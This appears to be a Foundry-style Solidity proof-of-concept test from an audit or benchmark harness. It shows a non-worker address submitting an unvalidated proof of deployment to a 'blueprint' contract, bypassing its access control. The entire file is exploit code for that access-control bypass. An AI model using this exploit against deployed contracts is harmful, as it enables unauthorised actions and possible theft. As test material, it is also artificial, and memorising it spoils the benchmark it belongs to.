// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory server = "server";

        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, server);

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        bytes memory data = abi.encodeWithSelector(
            blueprint.submitProofOfDeployment.selector,
            pid,
            requestID,
            "arbitrary unvalidated proof"
        );

        bool ok = _bypass("nonWorkerSubmitProof", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-worker could not submit proof");
    }
}
